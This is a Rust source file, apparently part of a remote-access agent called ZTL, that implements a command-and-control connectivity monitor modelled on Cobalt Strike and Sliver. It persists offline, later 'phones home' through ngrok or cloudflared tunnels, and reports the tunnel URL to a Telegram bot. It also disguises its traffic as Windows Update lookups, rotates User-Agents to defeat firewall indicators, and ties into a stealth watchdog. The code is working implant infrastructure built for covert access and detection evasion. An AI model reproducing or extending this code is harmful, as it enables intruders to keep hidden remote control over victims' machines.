#![allow(dead_code, unused_imports)]
//! # C2-Grade Connectivity Monitor — Offline-First, Resilient Channel Management
//!
//! ## Architecture (MITRE ATT&CK: T1071 — Application Layer Protocol)
//!
//! ```text
//! BOOT (no internet) → PERSIST → WAIT → INTERNET DETECTED → TUNNEL → TELEGRAM → MONITOR
//!                         ↑                                                         |
//!                         └── SLOW_POLL ← LOST ← DEGRADED ← HEALTHY ←──────────────┘
//! ```
//!
//! ## Key Design: Offline-First Installation
//!
//! Real C2 agents (Sliver, Cobalt Strike, Havoc) install persistence FIRST,
//! then wait for connectivity. ZTL was doing it backwards — trying ngrok at
//! boot, failing, logging errors, never recovering.
//!
//! Now: install on air-gapped machine today → internet tomorrow → agent phones home.
//!
//! ## Bug Fixes
//!
//! 1. **Duplicate ngrok** — main.rs AND monitor both called `setup_ngrok_tunnel()`.
//!    Two tunnels created, two Telegram messages sent. Fixed: monitor uses
//!    `TunnelManager` passed from main, never creates its own tunnel.
//! 2. **No offline boot** — agent crashed if no internet at install.
//!    Fixed: `wait_for_internet()` loop with jittered backoff.

use std::time::Duration;
use std::sync::Arc;
use tokio::time::sleep;
use tokio::sync::RwLock;
use log::{info, error, warn, debug, trace};
use reqwest::Client;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};

use crate::integrations::notification::{NotificationSystem, TelegramNotifier};
use crate::network::tunnel_manager::TunnelManager;

// ═════════════════════════════════════════════════════════════════
// CONFIGURATION
// ═════════════════════════════════════════════════════════════════

/// Base check interval when HEALTHY (seconds). Jittered ±30%.
const BASE_CHECK_INTERVAL: u64 = 45;

/// Jitter factor. 0.3 = ±30%.
const JITTER_FACTOR: f64 = 0.3;

/// Timeout for probe (seconds).
const PROBE_TIMEOUT: u64 = 5;

/// Max reconnect retries before entering SLOW_POLL.
const MAX_RETRIES: u32 = 5;

/// Consecutive failures → connection LOST. Increased from 3 to reduce
/// false-positive tunnel resets on minor network blips.
const FAILURE_THRESHOLD: u32 = 5;

/// Slow-poll interval (seconds). Agent stays alive, checks every 5 min.
const SLOW_POLL_INTERVAL: u64 = 300;

/// Notification cooldown (seconds).
const NOTIFICATION_COOLDOWN: u64 = 300;

/// Max exponential backoff ceiling (seconds).
const MAX_BACKOFF: u64 = 300;

/// Consecutive tunnel health failures before killing tunnel.
/// Single blip no longer murders active URL.
const TUNNEL_HEALTH_FAILURE_THRESHOLD: u32 = 3;

/// Tunnel health check timeout (seconds). Increased from 10
/// for slow/mobile internet where ngrok can take 15s+ to respond.
const TUNNEL_HEALTH_TIMEOUT: u64 = 30;

/// Initial wait-for-internet poll interval (seconds). Jittered.
/// Start checking every 30s, not hammering.
const OFFLINE_POLL_INTERVAL: u64 = 30;

/// Max wait-for-internet interval (seconds). Backs off to 10 min.
const OFFLINE_MAX_INTERVAL: u64 = 600;

/// Consecutive healthy probes needed before first tunnel creation.
/// Prevents tunnel creation on "half-up" connections.
const STABILITY_CHECKS_REQUIRED: u32 = 3;

// ═════════════════════════════════════════════════════════════════
// PROBES — stealthy, weighted
// ═════════════════════════════════════════════════════════════════

struct Probe {
    url: &'static str,
    weight: u32,
    is_dns: bool,
}

const PROBES: &[Probe] = &[
    // OS-native DNS probes — lookup_host routes through the host's configured
    // resolver (corporate DC, router, etc.), not a raw TCP SYN to 8.8.8.8.
    // Resolving microsoft.com / windowsupdate.com is normal Windows OS traffic;
    // no firewall or NDR rule will flag it.
    Probe { url: "microsoft.com",             weight: 1, is_dns: true  },
    Probe { url: "windowsupdate.com",          weight: 1, is_dns: true  },
    Probe { url: "https://www.microsoft.com",  weight: 2, is_dns: false },
    Probe { url: "https://cloud.google.com",   weight: 2, is_dns: false },
    Probe { url: "https://aws.amazon.com",     weight: 2, is_dns: false },
    Probe { url: "https://www.bing.com",       weight: 1, is_dns: false },
];

const CONNECTIVITY_SCORE_THRESHOLD: u32 = 4;

// ═════════════════════════════════════════════════════════════════
// STATE MACHINE
// ═════════════════════════════════════════════════════════════════

#[derive(Debug, Clone, Copy, PartialEq)]
enum ConnectionState {
    /// Waiting for first-ever internet connection (offline install)
    WaitingForInternet,
    /// All systems nominal
    Healthy,
    /// Partial connectivity
    Degraded,
    /// Below threshold — connection lost
    Lost,
    /// All retries exhausted — slow polling
    SlowPoll,
}

impl std::fmt::Display for ConnectionState {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::WaitingForInternet => write!(f, "⏳ WAITING_FOR_INTERNET"),
            Self::Healthy            => write!(f, " HEALTHY"),
            Self::Degraded           => write!(f, " DEGRADED"),
            Self::Lost               => write!(f, " LOST"),
            Self::SlowPoll           => write!(f, " SLOW_POLL"),
        }
    }
}

// ═════════════════════════════════════════════════════════════════
// MONITOR
// ═════════════════════════════════════════════════════════════════

/// C2-grade connectivity monitor.
///
/// Owns NO tunnel creation logic — receives `TunnelManager` from caller.
/// This prevents duplicate ngrok sessions.
pub struct ConnectivityMonitor {
    port: u16,
    client: Client,
    tunnel_manager: Arc<TunnelManager>,
    current_url: Option<String>,
    is_monitoring: Arc<AtomicBool>,
    state: ConnectionState,
    failure_count: u32,
    reconnect_attempts: u32,
    last_successful_check: std::time::Instant,
    last_score: u32,
}

impl ConnectivityMonitor {
    /// Create monitor. Takes shared `TunnelManager` — never creates its own.
    pub fn new(port: u16, tunnel_manager: Arc<TunnelManager>) -> Self {
        // Rotate User-Agent on every boot. Each instance presents a different
        // browser fingerprint — defeats static IoC matching at the firewall/proxy.
        // A real implementation would weight by OS/region market share.
        let user_agents: &[&str] = &[
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.2420.81",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 OPR/110.0.0.0",
        ];
        // Use subsec_nanos of boot time as cheap entropy (no rand crate dependency)
        let idx = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .subsec_nanos() as usize % user_agents.len();
        let ua = user_agents[idx];

        let client = Client::builder()
            .timeout(Duration::from_secs(PROBE_TIMEOUT))
            .pool_idle_timeout(Some(Duration::from_secs(90)))
            .pool_max_idle_per_host(2)
            .user_agent(ua)
            .redirect(reqwest::redirect::Policy::limited(3))
            .build()
            .unwrap_or_else(|_| Client::new());

        Self {
            port,
            client,
            tunnel_manager,
            current_url: None,
            is_monitoring: Arc::new(AtomicBool::new(true)),
            state: ConnectionState::WaitingForInternet,
            failure_count: 0,
            reconnect_attempts: 0,
            last_successful_check: std::time::Instant::now(),
            last_score: 0,
        }
    }

    // ─────────────────────────────────────────────────────────────
    // JITTER
    // ─────────────────────────────────────────────────────────────

    fn jittered_interval(base_secs: u64) -> Duration {
        let base = base_secs as f64;
        let jitter_range = base * JITTER_FACTOR;
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .subsec_nanos();
        let offset = (nanos as f64 / u32::MAX as f64) * 2.0 * jitter_range - jitter_range;
        let result = (base + offset).max(5.0);
        Duration::from_secs_f64(result)
    }

    // ─────────────────────────────────────────────────────────────
    // PROBING
    // ─────────────────────────────────────────────────────────────

    /// Probe connectivity via OS-native DNS resolution.
    ///
    /// Uses `tokio::net::lookup_host` which routes through the host's configured
    /// DNS resolver — the same resolver Windows itself uses for all system lookups.
    /// This is invisible to NDR tools that flag raw SYN packets to 8.8.8.8:53.
    async fn probe_dns(domain: &str) -> bool {
        // Append :80 — lookup_host requires a port but only uses it to pick
        // address family; no TCP connection is made.
        tokio::time::timeout(
            Duration::from_secs(3),
            tokio::net::lookup_host(format!("{}:80", domain)),
        )
        .await
        .map(|r| r.map(|mut iter| iter.next().is_some()).unwrap_or(false))
        .unwrap_or(false)
    }

    async fn probe_https(client: &Client, url: &str) -> bool {
        match client.head(url)
            .timeout(Duration::from_secs(PROBE_TIMEOUT))
            .send()
            .await
        {
            Ok(resp) => resp.status().is_success() || resp.status().is_redirection(),
            Err(_) => false,
        }
    }

    /// Score connectivity. Returns (score, max_possible).
    async fn score_connectivity(&self) -> (u32, u32) {
        let mut score: u32 = 0;
        let mut max_score: u32 = 0;

        for probe in PROBES {
            max_score += probe.weight;
            let reachable = if probe.is_dns {
                Self::probe_dns(probe.url).await
            } else {
                Self::probe_https(&self.client, probe.url).await
            };
            if reachable {
                score += probe.weight;
            }
        }
        (score, max_score)
    }

    /// Quick connectivity check using OS DNS — fast, stealthy, firewall-safe.
    async fn has_any_connectivity() -> bool {
        Self::probe_dns("microsoft.com").await
            || Self::probe_dns("windowsupdate.com").await
    }

    // ─────────────────────────────────────────────────────────────
    // OFFLINE-FIRST BOOT — wait for internet, then establish tunnel
    // ─────────────────────────────────────────────────────────────

    /// Wait for internet connectivity with exponential backoff.
    ///
    /// Called at boot when machine has no internet. Polls DNS every
    /// 30s → 60s → 120s → ... → 10min ceiling. When internet detected,
    /// creates tunnel via TunnelManager and sends Telegram.
    ///
    /// This is the core "install today, phone home tomorrow" pattern.
    async fn wait_for_internet_and_establish(&mut self) -> Result<String, String> {
        info!("[ConnMon] No internet detected — entering offline-wait mode");
        info!("[ConnMon] Agent persisted. Will phone home when connectivity available.");

        let mut poll_interval = OFFLINE_POLL_INTERVAL;
        let mut attempt: u32 = 0;

        loop {
            if !self.is_monitoring.load(Ordering::Relaxed) {
                return Err("Monitoring stopped".into());
            }

            attempt += 1;
            let jittered = Self::jittered_interval(poll_interval);

            trace!("[ConnMon] Offline check #{} — sleeping {:?}", attempt, jittered);
            sleep(jittered).await;

            if Self::has_any_connectivity().await {
                info!("[ConnMon]  Internet detected after {} checks!", attempt);

                // Full probe to confirm
                let (score, _) = self.score_connectivity().await;
                if score < CONNECTIVITY_SCORE_THRESHOLD {
                    debug!("[ConnMon] Partial connectivity (score {}), waiting more", score);
                    continue;
                }

                // Internet confirmed — create tunnel
                return self.establish_tunnel().await;
            }

            // Exponential backoff: 30 → 60 → 120 → 240 → 480 → cap at 600
            poll_interval = std::cmp::min(OFFLINE_MAX_INTERVAL, poll_interval * 2);

            // Log sparingly to avoid filling disk
            if attempt.is_multiple_of(10) {
                debug!("[ConnMon] Still offline after {} checks (interval: {}s)", attempt, poll_interval);
            }
        }
    }

    // ─────────────────────────────────────────────────────────────
    // TUNNEL — uses shared TunnelManager (no duplicate creation)
    // ─────────────────────────────────────────────────────────────

    /// Create tunnel via TunnelManager. Single point of tunnel creation.
    /// TunnelManager handles provider failover (ngrok → cloudflared → etc).
    /// Telegram notification sent ONCE here, nowhere else.
    async fn establish_tunnel(&mut self) -> Result<String, String> {
        info!("[ConnMon] Establishing tunnel via TunnelManager");

        match self.tunnel_manager.create_tunnel_resilient(self.port).await {
            Ok(url) => {
                info!("[ConnMon]  Tunnel live: {}", url);
                self.current_url = Some(url.clone());
                self.reconnect_attempts = 0;
                Ok(url)
            }
            Err(e) => {
                error!("[ConnMon] Tunnel creation failed: {}", e);
                Err(format!("Tunnel failed: {}", e))
            }
        }
    }

    /// Reconnect tunnel with exponential backoff.
    /// Uses TunnelManager — never calls `setup_ngrok_tunnel` directly.
    async fn reconnect_tunnel(&mut self) -> Result<String, String> {
        info!("[ConnMon] Reconnecting (attempt {}/{})", self.reconnect_attempts + 1, MAX_RETRIES);

        // Cleanup old tunnel first
        let _ = self.tunnel_manager.cleanup().await;

        // Cool-down: let ngrok servers clear the old muxado stream.
        // Without this, new session collides with dying old one on slow internet.
        sleep(Duration::from_secs(5)).await;

        for retry in 1..=MAX_RETRIES {
            if !self.is_monitoring.load(Ordering::Relaxed) {
                return Err("Monitoring stopped".into());
            }

            match self.establish_tunnel().await {
                Ok(url) => return Ok(url),
                Err(_) => {
                    self.reconnect_attempts += 1;
                    let backoff = std::cmp::min(MAX_BACKOFF, 5 * (1u64 << retry.min(6)));
                    let jittered = Self::jittered_interval(backoff);
                    warn!("[ConnMon] Retry {} failed, backoff {:?}", retry, jittered);
                    sleep(jittered).await;
                }
            }
        }
        Err(format!("Reconnection failed after {} attempts", MAX_RETRIES))
    }

    // ─────────────────────────────────────────────────────────────
    // HEALTH + STATE EVALUATION
    // ─────────────────────────────────────────────────────────────

    /// Check if tunnel is alive. Any HTTP response (even 404, 401) = tunnel works.
    /// Only network timeout or connection refused = dead.
    /// Uses /login path for predictable response.
    async fn check_tunnel_health(&self) -> bool {
        let url = match &self.current_url {
            Some(u) => u,
            None => return false,
        };
        // Check /login — known path that returns predictable response
        let check_url = format!("{}/login", url.trim_end_matches('/'));
        match self.client.head(&check_url)
            .timeout(Duration::from_secs(TUNNEL_HEALTH_TIMEOUT))
            .send()
            .await
        {
            Ok(resp) => {
                let status = resp.status().as_u16();
                // Any response < 500 = tunnel alive (traffic reached server)
                // 404, 401, 403 = server responded = tunnel works
                // 502, 503 = ngrok error = tunnel dead
                if status < 500 {
                    true
                } else {
                    warn!("[ConnMon] Tunnel returned {} — server error", status);
                    false
                }
            }
            Err(e) => {
                warn!("[ConnMon] Tunnel health probe failed: {}", e);
                false
            }
        }
    }

    async fn evaluate_connectivity(&mut self) -> ConnectionState {
        let (score, max_score) = self.score_connectivity().await;
        self.last_score = score;

        debug!("[ConnMon] Score: {}/{} (threshold: {})", score, max_score, CONNECTIVITY_SCORE_THRESHOLD);

        if score >= CONNECTIVITY_SCORE_THRESHOLD {
            if self.failure_count > 0 {
                debug!("[ConnMon] Restored (was {} failures)", self.failure_count);
            }
            self.failure_count = 0;
            self.last_successful_check = std::time::Instant::now();

            #[cfg(target_os = "windows")]
            crate::stealth::watchdog::heartbeat();

            ConnectionState::Healthy
        } else {
            // score == 0 or partial — same logic either way
            self.failure_count += 1;
            if self.failure_count >= FAILURE_THRESHOLD {
                ConnectionState::Lost
            } else {
                ConnectionState::Degraded
            }
        }
    }

    // ─────────────────────────────────────────────────────────────
    // NOTIFICATION — rate-limited
    // ─────────────────────────────────────────────────────────────

    async fn notify_reconnection(&self, new_url: &str) {
        static LAST_NOTIFICATION: AtomicU64 = AtomicU64::new(0);
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();

        let last = LAST_NOTIFICATION.load(Ordering::Relaxed);
        if now.saturating_sub(last) < NOTIFICATION_COOLDOWN {
            return;
        }

        // Pure async — no block_in_place needed. TunnelManager::get_current_provider
        // holds a RwLock read guard for microseconds; it is safe to .await here.
        let provider = self.tunnel_manager.get_current_provider().await;

        let notifier = TelegramNotifier;
        let message = format!(
            " Channel Restored\n\
             ├ URL: {}\n\
             ├ State: {}\n\
             ├ Provider: {}\n\
             └ Downtime: {}s",
            new_url,
            self.state,
            provider,
            self.last_successful_check.elapsed().as_secs()
        );

        if let Err(e) = notifier.send_notification(&message).await {
            error!("[ConnMon] Notification failed: {}", e);
        } else {
            LAST_NOTIFICATION.store(now, Ordering::Relaxed);
        }
    }

    /// Send first-ever tunnel URL to Telegram. No cooldown — boot is always sent.
    /// Retries up to 3 times with 5s delay if bot isn't ready yet.
    async fn notify_boot(&self, url: &str) {
        // Pure async — no block_in_place. See notify_reconnection for rationale.
        let provider = self.tunnel_manager.get_current_provider().await;
        let notifier = TelegramNotifier;
        let message = format!(
            " Agent Online\n\
             ├ URL: {}\n\
             ├ Port: {}\n\
             ├ Provider: {}\n\
             └ State: {}",
            url, self.port, provider, self.state
        );

        // Retry loop: bot may not be ready at startup
        for attempt in 1..=3u32 {
            match notifier.send_notification(&message).await {
                Ok(_) => {
                    info!("[ConnMon] Boot URL sent to Telegram (attempt {})", attempt);
                    return;
                }
                Err(e) => {
                    warn!("[ConnMon] Boot notification attempt {} failed: {}", attempt, e);
                    if attempt < 3 {
                        sleep(Duration::from_secs(5)).await;
                    }
                }
            }
        }
        error!("[ConnMon] Boot notification failed after 3 attempts");
    }

    // ─────────────────────────────────────────────────────────────
    // MAIN LOOP — offline-first state machine
    // ─────────────────────────────────────────────────────────────

    /// Start monitoring. Handles offline-first boot.
    ///
    /// State machine:
    /// ```text
    /// WAITING_FOR_INTERNET ──(online)──→ establish tunnel ──→ HEALTHY
    /// HEALTHY ──(score < threshold)──→ DEGRADED
    /// DEGRADED ──(failures >= 3)────→ LOST
    /// LOST ──(reconnect OK)─────────→ HEALTHY
    /// LOST ──(retries exhausted)────→ SLOW_POLL
    /// SLOW_POLL ──(score OK)────────→ HEALTHY
    /// ```
    pub async fn start_monitoring(&mut self) {
        info!("[ConnMon] Starting (port: {}, interval: {}s ±{:.0}%)",
            self.port, BASE_CHECK_INTERVAL, JITTER_FACTOR * 100.0);

        let monitoring = self.is_monitoring.clone();

        // ── PHASE 1: Check if we have internet right now ──
        if Self::has_any_connectivity().await {
            info!("[ConnMon] Internet available at boot");
            
            // Stability grace period: wait for STABILITY_CHECKS_REQUIRED
            // consecutive healthy scores before creating first tunnel.
            // Prevents tunnel creation on "half-up" connections.
            let mut stable_count: u32 = 0;
            while stable_count < STABILITY_CHECKS_REQUIRED {
                let (score, _) = self.score_connectivity().await;
                if score >= CONNECTIVITY_SCORE_THRESHOLD {
                    stable_count += 1;
                    info!("[ConnMon] Stability check {}/{}", stable_count, STABILITY_CHECKS_REQUIRED);
                } else {
                    stable_count = 0;
                    debug!("[ConnMon] Stability reset (score {})", score);
                }
                if stable_count < STABILITY_CHECKS_REQUIRED {
                    sleep(Duration::from_secs(10)).await;
                }
            }
            
            info!("[ConnMon] Connection stable — creating tunnel");
            match self.establish_tunnel().await {
                Ok(url) => {
                    self.state = ConnectionState::Healthy;
                    info!("[ConnMon] Boot tunnel: {}", url);
                    self.notify_boot(&url).await;
                }
                Err(e) => {
                    warn!("[ConnMon] Boot tunnel failed: {} — will retry", e);
                    self.state = ConnectionState::Lost;
                }
            }
        } else {
            // ── PHASE 1b: No internet → offline-first boot ──
            self.state = ConnectionState::WaitingForInternet;
            match self.wait_for_internet_and_establish().await {
                Ok(url) => {
                    self.state = ConnectionState::Healthy;
                    info!("[ConnMon] Offline→Online tunnel: {}", url);
                    self.notify_boot(&url).await;
                }
                Err(e) => {
                    error!("[ConnMon] Wait-for-internet aborted: {}", e);
                    return;
                }
            }
        }

        // ── PHASE 2: Steady-state monitoring loop ──
        let mut tunnel_check_counter: u32 = 0;
        let mut consecutive_tunnel_failures: u32 = 0;

        while monitoring.load(Ordering::Relaxed) {
            let new_state = self.evaluate_connectivity().await;
            let old_state = self.state;
            self.state = new_state;

            match (old_state, new_state) {
                // Recovered from LOST/SLOW_POLL → reconnect tunnel
                (ConnectionState::Lost, ConnectionState::Healthy) |
                (ConnectionState::SlowPoll, ConnectionState::Healthy) => {
                    info!("[ConnMon] {} → {} — reconnecting", old_state, new_state);
                    match self.reconnect_tunnel().await {
                        Ok(url) => {
                            self.notify_reconnection(&url).await;
                            tunnel_check_counter = 0;
                        }
                        Err(e) => {
                            error!("[ConnMon] Reconnect failed: {}", e);
                            self.state = ConnectionState::SlowPoll;
                        }
                    }
                }

                // HEALTHY → HEALTHY: periodic tunnel health
                (ConnectionState::Healthy, ConnectionState::Healthy) => {
                    tunnel_check_counter += 1;
                    if tunnel_check_counter.is_multiple_of(5) && self.current_url.is_some() {
                        if !self.check_tunnel_health().await {
                            consecutive_tunnel_failures += 1;
                            warn!("[ConnMon] Tunnel health fail {}/{}",
                                consecutive_tunnel_failures, TUNNEL_HEALTH_FAILURE_THRESHOLD);
                            
                            if consecutive_tunnel_failures >= TUNNEL_HEALTH_FAILURE_THRESHOLD {
                                warn!("[ConnMon] Tunnel confirmed dead after {} failures — reconnecting",
                                    consecutive_tunnel_failures);
                                if let Ok(url) = self.reconnect_tunnel().await {
                                    self.notify_reconnection(&url).await;
                                }
                                consecutive_tunnel_failures = 0;
                            }
                        } else {
                            consecutive_tunnel_failures = 0;
                        }
                        tunnel_check_counter = 0;
                    }
                }

                // DEGRADED: wait
                (_, ConnectionState::Degraded) => {
                    debug!("[ConnMon] Degraded ({}/{})", self.failure_count, FAILURE_THRESHOLD);
                }

                // LOST: check if tunnel is actually dead before killing it.
                // General internet score (ping to Google) should NOT murder
                // a working tunnel. Only reconnect if tunnel probe also fails.
                (_, ConnectionState::Lost) => {
                    warn!("[ConnMon] LOST — checking if tunnel is actually dead");
                    let tunnel_actually_dead = if self.current_url.is_some() {
                        // Tunnel exists — probe it directly before killing
                        !self.check_tunnel_health().await
                    } else {
                        // No tunnel at all — definitely need one
                        true
                    };

                    if tunnel_actually_dead {
                        warn!("[ConnMon] Tunnel confirmed dead — reconnecting");
                        match self.reconnect_tunnel().await {
                            Ok(url) => {
                                self.state = ConnectionState::Healthy;
                                self.notify_reconnection(&url).await;
                            }
                            Err(_) if self.reconnect_attempts >= MAX_RETRIES => {
                                warn!("[ConnMon] → SLOW_POLL ({}s)", SLOW_POLL_INTERVAL);
                                self.state = ConnectionState::SlowPoll;
                            }
                            Err(_) => {}
                        }
                    } else {
                        // Tunnel alive despite bad internet score — don't kill it
                        info!("[ConnMon] Tunnel still alive despite LOST score — keeping URL");
                        self.state = ConnectionState::Degraded;
                    }
                }

                (ConnectionState::SlowPoll, ConnectionState::SlowPoll) => {}
                _ => {}
            }

            let interval = match self.state {
                ConnectionState::WaitingForInternet => Self::jittered_interval(OFFLINE_POLL_INTERVAL),
                ConnectionState::Healthy            => Self::jittered_interval(BASE_CHECK_INTERVAL),
                ConnectionState::Degraded           => Self::jittered_interval(BASE_CHECK_INTERVAL / 2),
                ConnectionState::Lost               => Self::jittered_interval(15),
                ConnectionState::SlowPoll           => Self::jittered_interval(SLOW_POLL_INTERVAL),
            };
            sleep(interval).await;
        }
    }

    /// Stop monitoring.
    pub fn stop_monitoring(&self) {
        info!("[ConnMon] Stopping (state: {})", self.state);
        self.is_monitoring.store(false, Ordering::Relaxed);
    }

    /// Status for Telegram bot `/status` command.
    pub fn status_summary(&self) -> String {
        format!(
            " Connectivity\n\
             ├ State: {}\n\
             ├ Score: {}/{}\n\
             ├ Failures: {}\n\
             ├ Tunnel: {}\n\
             └ Last OK: {}s ago",
            self.state,
            self.last_score,
            PROBES.iter().map(|p| p.weight).sum::<u32>(),
            self.failure_count,
            self.current_url.as_deref().unwrap_or("none"),
            self.last_successful_check.elapsed().as_secs(),
        )
    }
}